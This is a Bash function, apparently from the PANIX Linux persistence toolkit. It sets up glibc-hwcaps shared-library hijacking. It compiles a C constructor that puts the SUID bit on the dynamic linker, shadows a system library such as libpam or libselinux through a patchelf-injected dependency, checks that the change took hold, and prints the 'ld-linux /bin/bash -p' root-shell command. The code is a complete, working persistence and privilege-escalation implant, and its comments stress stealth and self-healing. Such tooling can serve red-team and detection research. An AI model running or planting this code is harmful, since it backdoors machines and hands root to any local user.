setup_hwcaps() {
	local default=0
	local target_lib=""

	# glibc-hwcaps shared library hijacking persistence.
	#
	# Abuses glibc's hardware capabilities directory mechanism (glibc ≥ 2.33)
	# to shadow a legitimate shared library. The dynamic linker (ld.so) checks
	# <lib_dir>/glibc-hwcaps/<level>/ BEFORE the standard library path. By
	# placing a modified copy of a real library in the hwcaps directory, we can
	# inject a constructor that fires whenever ANY process loads that library.
	#
	# The constructor sets the SUID bit on the dynamic linker (ld-linux-*.so.2).
	# This is:
	#   - Safe: no fork(), no exec(), no network — just stat() + chmod()
	#   - Idempotent: SUID already set? Return immediately (NOP, one stat() call)
	#   - Self-healing: remove the SUID bit and the next root process restores it
	#   - Stealthy: no new files, no file copies, no config changes
	#
	# Privilege escalation: /path/to/ld-linux-x86-64.so.2 /bin/bash -p
	#
	# Root only: requires writing to system library paths.
	#
	# Ref: man ld.so (glibc-hwcaps), glibc commit "Add glibc-hwcaps support"

	usage_hwcaps() {
		echo "Usage: ./panix.sh --hwcaps [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Set SUID on dynamic linker (safe, self-healing)"
		echo "  --lib <library>                    Target library to shadow (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--lib )
				shift
				target_lib="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --hwcaps --default"
				echo ""
				echo "--default (specific library):"
				echo "sudo ./panix.sh --hwcaps --default --lib libpcre2-8.so.0"
				exit 0
				;;
			--help|-h )
				usage_hwcaps
				exit 0
				;;
			* )
				echo "Invalid option for --hwcaps: $1"
				echo "Try './panix.sh --hwcaps --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 0 ]]; then
		echo "Error: --default must be specified."
		echo "Try './panix.sh --hwcaps --help' for more information."
		exit 1
	fi

	# Check gcc
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# Check patchelf
	if ! command -v patchelf &>/dev/null; then
		echo "Error: patchelf is required but not installed."
		echo "Install with: apt install patchelf (Debian/Ubuntu) or yum install patchelf (RHEL/CentOS)"
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the dynamic linker path
	# ================================================================
	# The ELF interpreter is embedded in every ELF binary. We extract it
	# from /bin/sh to get the exact path for this system.

	local ld_path=""
	if command -v readelf &>/dev/null; then
		ld_path=$(readelf -l /bin/sh 2>/dev/null | grep "interpreter:" | sed 's/.*\[//;s/\]//')
	fi

	# Fallback: check common paths
	if [[ -z "$ld_path" || ! -f "$ld_path" ]]; then
		for candidate in /lib64/ld-linux-x86-64.so.2 /lib/ld-linux-x86-64.so.2 /lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 /lib/ld-linux-aarch64.so.1; do
			if [[ -f "$candidate" ]]; then
				ld_path="$candidate"
				break
			fi
		done
	fi

	if [[ -z "$ld_path" || ! -f "$ld_path" ]]; then
		echo "[-] Error: Could not locate the dynamic linker (ld-linux-*.so.2)."
		exit 1
	fi

	# Resolve symlink to get the actual file
	local ld_real_path
	ld_real_path=$(readlink -f "$ld_path")

	echo "[*] Dynamic linker: $ld_path"
	if [[ "$ld_path" != "$ld_real_path" ]]; then
		echo "[*] Resolved to:    $ld_real_path"
	fi

	# ================================================================
	# Step 2: Detect the system library directory
	# ================================================================

	local lib_dir=""
	for candidate in /lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib; do
		if [[ -d "$candidate" ]] && ls "${candidate}"/libc.so* &>/dev/null; then
			lib_dir="$candidate"
			break
		fi
	done

	if [[ -z "$lib_dir" ]]; then
		echo "[-] Error: Could not locate the system library directory."
		exit 1
	fi

	echo "[*] System library directory: $lib_dir"

	# ================================================================
	# Step 3: Detect the CPU's hwcaps level
	# ================================================================

	local hwcaps_level=""

	if grep -q "avx512" /proc/cpuinfo 2>/dev/null; then
		hwcaps_level="x86-64-v4"
	elif grep -q "avx2" /proc/cpuinfo 2>/dev/null; then
		hwcaps_level="x86-64-v3"
	elif grep -q "sse4_2" /proc/cpuinfo 2>/dev/null; then
		hwcaps_level="x86-64-v2"
	fi

	if [[ -z "$hwcaps_level" ]]; then
		local arch
		arch=$(uname -m)
		if [[ "$arch" == "aarch64" ]]; then
			echo "[-] Error: glibc-hwcaps on aarch64 uses different subdirectory names."
			echo "    This module currently supports x86-64 only."
			exit 1
		else
			echo "[-] Error: Could not detect CPU hwcaps level from /proc/cpuinfo."
			echo "    Supported: x86-64-v2, x86-64-v3, x86-64-v4."
			exit 1
		fi
	fi

	echo "[*] Detected CPU hwcaps level: $hwcaps_level"

	local hwcaps_dir="${lib_dir}/glibc-hwcaps/${hwcaps_level}"

	# ================================================================
	# Step 4: Select the target library to shadow
	# ================================================================

	if [[ -z "$target_lib" ]]; then
		local candidates=(
			"libselinux.so.1"     # coreutils (ls, id, cat, grep, cp, mv, ...)
			"libpcre2-8.so.0"     # loaded as dependency of libselinux
			"libpam.so.0"         # all PAM-aware programs
			"libsystemd.so.0"     # systemd services, journalctl
			"libcap.so.2"         # capability-aware tools
			"libaudit.so.1"       # audit framework
			"libcrypt.so.1"       # PAM password hashing
		)

		for candidate in "${candidates[@]}"; do
			if [[ -f "${lib_dir}/${candidate}" ]]; then
				target_lib="$candidate"
				break
			fi
		done

		if [[ -z "$target_lib" ]]; then
			echo "[-] Error: Could not auto-detect a suitable target library."
			echo "    Specify one with --lib <library>"
			exit 1
		fi

		echo "[*] Auto-detected target library: $target_lib"
	else
		if [[ ! -f "${lib_dir}/${target_lib}" ]]; then
			echo "[-] Error: '${target_lib}' not found in ${lib_dir}."
			exit 1
		fi
		echo "[*] Target library: $target_lib"
	fi

	local real_lib_path="${lib_dir}/${target_lib}"
	local shadow_lib_path="${hwcaps_dir}/${target_lib}"

	# ================================================================
	# Step 5: Compile the payload shared library
	# ================================================================
	# The constructor is minimal and inherently safe:
	#   stat(ld.so) → already SUID? Return (NOP). One syscall.
	#   Not SUID + euid==0? → chmod to add SUID bit. One syscall.
	#   Not root? → Return. One syscall.
	#
	# No fork, no exec, no network, no env changes.
	# Completely safe in ANY process — sshd, systemd, cron, everything.

	local payload_so_name="libpanix_hwcaps.so"
	local payload_so_path="${lib_dir}/${payload_so_name}"
	local c_source="/tmp/.panix_hwcaps.c"

	cat > "$c_source" <<- 'CEOF'
	// PANIX glibc-hwcaps SUID persistence
	// Sets the SUID bit on the dynamic linker (ld-linux-*.so.2).
	// If already SUID → returns immediately (NOP, one stat() call).
	// No fork, no exec, no network — just stat() + chmod().
	#include <unistd.h>
	#include <sys/types.h>
	#include <sys/stat.h>

	#define LD_PATH "PANIX_LD_PATH"

	__attribute__((constructor))
	static void panix_init(void) {
	    struct stat st;
	    if (stat(LD_PATH, &st) != 0) return;
	    if (st.st_mode & S_ISUID) return;
	    if (geteuid() != 0) return;
	    chmod(LD_PATH, st.st_mode | S_ISUID);
	}
	CEOF

	# Replace placeholder with actual dynamic linker path
	sed -i "s|PANIX_LD_PATH|${ld_real_path}|" "$c_source"

	echo "[*] Compiling payload shared library..."
	"$compiler" -shared -fPIC -o "$payload_so_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile payload shared library."
		rm -f "$c_source"
		exit 1
	fi

	chmod 0644 "$payload_so_path"
	rm -f "$c_source"
	echo "[+] Compiled payload library: $payload_so_path"

	# ================================================================
	# Step 6: Create the hwcaps directory and copy the real library
	# ================================================================

	mkdir -p "$hwcaps_dir"
	echo "[+] Created hwcaps directory: $hwcaps_dir"

	cp "$real_lib_path" "$shadow_lib_path"
	chmod --reference="$real_lib_path" "$shadow_lib_path"
	echo "[+] Copied library: $real_lib_path -> $shadow_lib_path"

	# ================================================================
	# Step 7: Inject the payload .so as a DT_NEEDED dependency
	# ================================================================

	echo "[*] Injecting payload dependency with patchelf..."
	patchelf --add-needed "$payload_so_name" "$shadow_lib_path" 2>&1
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: patchelf failed to inject DT_NEEDED entry."
		rm -f "$shadow_lib_path" "$payload_so_path"
		rmdir "$hwcaps_dir" 2>/dev/null
		exit 1
	fi

	echo "[+] Injected DT_NEEDED: $payload_so_name into $shadow_lib_path"

	# ================================================================
	# Step 8: Update the dynamic linker cache
	# ================================================================

	echo "[*] Updating dynamic linker cache (ldconfig)..."
	ldconfig 2>/dev/null
	echo "[+] Cache updated."

	# ================================================================
	# Step 9: Validate
	# ================================================================
	# Run 'id' to trigger the constructor, then verify:
	# 1. 'id' still works (system not broken)
	# 2. The SUID bit was actually set on ld.so

	echo ""
	echo "[*] Validating..."

	if ! id &>/dev/null; then
		echo "[!] WARNING: 'id' failed — rolling back!"
		rm -f "$shadow_lib_path" "$payload_so_path"
		ldconfig 2>/dev/null
		rmdir "$hwcaps_dir" 2>/dev/null
		rmdir "$(dirname "$hwcaps_dir")" 2>/dev/null
		echo "[+] Rolled back all changes."
		exit 1
	fi

	# Check that SUID was set on ld.so
	if [[ -u "$ld_real_path" ]]; then
		echo "[+] Validation passed: SUID bit set on $ld_real_path"
	else
		echo "[!] WARNING: SUID bit not set — constructor may not have fired."
		echo "[!] This could mean the hwcaps shadow library was not loaded."
		echo "[!] Rolling back..."
		rm -f "$shadow_lib_path" "$payload_so_path"
		ldconfig 2>/dev/null
		rmdir "$hwcaps_dir" 2>/dev/null
		rmdir "$(dirname "$hwcaps_dir")" 2>/dev/null
		echo "[+] Rolled back all changes."
		exit 1
	fi

	# Leave a marker file for the revert module
	echo "# PANIX hwcaps persistence" > "${hwcaps_dir}/.panix_marker"
	echo "target_lib=${target_lib}" >> "${hwcaps_dir}/.panix_marker"
	echo "payload_so=${payload_so_path}" >> "${hwcaps_dir}/.panix_marker"
	echo "ld_path=${ld_real_path}" >> "${hwcaps_dir}/.panix_marker"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] glibc-hwcaps SUID persistence established!"
	echo "[*] Technique: shadow library + SUID dynamic linker"
	echo "[*] Hwcaps level:    $hwcaps_level"
	echo "[*] Shadow library:  $shadow_lib_path"
	echo "[*] Payload library: $payload_so_path"
	echo "[*] Dynamic linker:  $ld_real_path (SUID)"
	echo ""
	echo "[*] Get root shell:"
	echo "    $ld_path /bin/bash -p"
	echo ""
	echo "[*] Self-healing: remove the SUID bit and the next root process restores it."
	echo "[*] Constructor is a NOP when SUID is already set (one stat() call)."
	echo "[*] No fork, no exec, no network, no new files."
}
